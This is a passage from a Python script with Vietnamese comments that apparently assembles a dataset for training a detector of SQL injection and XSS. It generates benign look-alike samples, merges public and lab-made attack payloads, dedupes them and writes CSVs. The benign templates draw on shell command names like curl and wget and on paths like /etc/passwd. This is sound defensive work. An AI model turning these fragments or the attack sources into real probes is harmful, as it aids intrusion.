        "<!DOCTYPE {r} [<!ELEMENT {r} ({k})><!ELEMENT {k} (#PCDATA)>]><{r}><{k}>{thing}</{k}></{r}>", "<!ELEMENT {r} ({k}, qty)>", "<!ATTLIST {r} {k} CDATA #REQUIRED>",
        "<?xml version=\"1.0\" standalone=\"yes\"?><{r}><{k}>{a}</{k}></{r}>", "<!DOCTYPE html SYSTEM \"about:legacy-compat\"><html><body>{thing}</body></html>",
        "Ví dụ DTD: <!ELEMENT {r} ({k}+)> nghĩa là gì?", "<!DOCTYPE {r} [\n<!ELEMENT {r} EMPTY>\n<!ATTLIST {r} id CDATA \"{a}\">\n]>\n<{r} id=\"{b}\"/>"],
}


def lab_benign(rng):
    pick, out = rng.choice, {}
    dirs = ["images", "docs", "uploads", "reports", "static", "assets", "backup", "bai_tap", "tai_lieu", "photos", "src", "public"]
    cmds = ["ls", "cat", "grep", "ping", "find", "echo", "whoami", "curl", "chmod", "tail", "sleep", "id", "ps", "netstat", "wget", "uname"]
    variables = ["name", "user", "title", "order_id", "price", "email", "message", "item", "product", "first_name", "total", "city"]
    roots = ["order", "book", "user", "product", "invoice", "student", "data"]
    for kind, templates in BENIGN_TPL.items():
        want, made = N_BENIGN // len(BENIGN_TPL), 0
        per_template = collections.Counter()
        for tries in range(200000):
            if made >= want:
                break
            t = templates[tries % len(templates)]
            if per_template[t] >= 45:
                continue
            text = t.format(
                a=rng.randint(2, 60), b=rng.randint(2, 99), n=rng.randint(100, 900), d=rng.randint(1, 9), m=rng.randint(1, 12), y=rng.randint(2015, 2026),
                sys=pick(["/etc/hosts", "/etc/fstab", "/var/log/syslog", "/etc/nginx/nginx.conf", "/etc/passwd", "C:\\Windows\\System32\\drivers\\etc\\hosts", "/usr/local/bin", "php.ini"]),
                os=pick(["Ubuntu", "Windows", "macOS", "Debian", "CentOS"]), dir=pick(dirs), dir2=pick(dirs), f=pick(["report.pdf", "avatar.png", "bai_tap.docx", "data.csv", "logo.svg", "index.html", "style.css", "anh_bia.jpg"]),
                web=pick(["css/style.css", "images/logo.png", "js/app.js", "components/Button", "utils/date", "index.html", "lib/api", "assets/font.woff2"]), u=pick(["minh", "lan", "student", "hoa", "admin", "nam", "thu"]), u2=pick(["huy", "linh", "sarah", "john"]),
                c=pick(cmds), c2=pick(cmds), c3=pick(cmds), pkg=pick(["flask", "pandas", "requests", "numpy"]), pet=pick(["dog", "rabbit", "horse", "parrot"]), thing=pick(base.THINGS + base.VTHINGS), thing2=pick(base.THINGS),
                var=pick(variables), var2=pick(variables), eng=pick(["Jinja2", "Vue", "Handlebars", "Thymeleaf", "ERB", "Blade", "Twig"]), eng2=pick(["Pug", "EJS", "Mustache", "Smarty"]), r=pick(roots), k=pick(["name", "title", "id", "email", "price"]))
            if rng.random() < .1:
                text = urllib.parse.quote_plus(text)
            per_template[t] += 1
            if text not in out:
                out[text] = base.record(text, "Benign", kind, base.group_id("benign", f"{kind}|{t}"), "lab_generated", f"template:{kind}",
                                        "mẫu hợp lệ dễ nhầm, tự tạo trong lab", form=None if text.startswith("http") else "payload")
                made += 1
    return list(out.values())


# ---------------------------------------------------------------- lắp ráp
def existing(root):
    """Chuỗi và nhóm đã có trong dữ liệu cũ và trong bộ 942 ca. Mẫu mới trùng với chúng sẽ bị bỏ."""
    texts, groups = set(), set()
    names = [f"dataset/raw/{n}_payloads.csv" for n in ("sqli", "xss", "benign")] + ["testing/redteam_cases.csv"]
    for name in names:
        with open(root / name, encoding="utf-8", newline="") as f:
            for r in csv.DictReader(f):
                texts.add(base.canon(r["payload"]))
                groups.add(r["variant_group"])
    return texts, groups


def limit_groups(rows, rng):
    seen, out = collections.Counter(), []
    for r in rng.sample(rows, len(rows)):
        seen[r["variant_group"]] += 1
        if seen[r["variant_group"]] <= PER_GROUP:
            out.append(r)
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--cache", type=pathlib.Path, default=pathlib.Path(tempfile.gettempdir()) / "wad_sources", help="thư mục chứa file nguồn đã tải")
    ap.add_argument("--out", type=pathlib.Path, default=base.ROOT, help="thư mục gốc để ghi kết quả")
    a = ap.parse_args()
    stats = collections.Counter()
    with ThreadPoolExecutor(8) as ex:
        list(ex.map(lambda i: base.fetch(a.cache, i), [i for v in SOURCES.values() for i in v]))

    old_texts, old_groups = existing(base.ROOT)
    data = {}
    for n, label in enumerate(CAP):
        rng = random.Random(SEED + n)          # mỗi lớp một bộ sinh riêng: sửa lớp này không làm đổi lớp khác
        public = base.dedupe(public_rows(a.cache, label, stats), stats, label)
        rows = base.dedupe(public + lab_attacks(label, rng), stats, label)
        data[label] = base.spread(limit_groups(rows, rng), CAP[label], rng)
    data["Benign"] = lab_benign(random.Random(SEED + 9))

    owner = collections.defaultdict(set)
    for label, rows in data.items():
        for r in rows:
            owner[base.canon(r["payload"])].add(label)
    for n, label in enumerate(data):
        keep = [r for r in data[label] if len(owner[base.canon(r["payload"])]) == 1 and base.canon(r["payload"]) not in old_texts]
        stats[f"{label}: bỏ vì trùng lớp khác hoặc trùng dữ liệu cũ"] += len(data[label]) - len(keep)
        rng = random.Random(SEED + 20 + n)
        data[label] = base.dedupe(base.with_urls(keep, rng), stats, label)
        rng.shuffle(data[label])
        assert not {r["variant_group"] for r in data[label]} & old_groups, f"{label}: trùng nhóm với dữ liệu cũ"

    info = {"seed": SEED, "per_group": PER_GROUP, "commits": {k: base.REPOS[k][1] for k in (_P, _S)}, "train": {}, "filter": dict(sorted(stats.items()))}
    for label, rows in data.items():
        name, prefix = FILES[label]
        base.write(a.out / "dataset" / "raw" / f"{name}_payloads.csv", rows, prefix)
        count = lambda k: dict(sorted(collections.Counter(r[k] for r in rows).items()))
        info["train"][label] = {"file": f"{name}_payloads.csv", "total": len(rows), "variant_groups": len({r["variant_group"] for r in rows}),
                                **{k: count(k) for k in ("source", "sample_type", "input_form", "encoding")}}
    text = json.dumps(info, ensure_ascii=False, indent=2)
    (a.out / "dataset" / "raw" / "build_stats_multi.json").write_text(text + "\n", encoding="utf-8", newline="\n")
    print(text)


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    main()
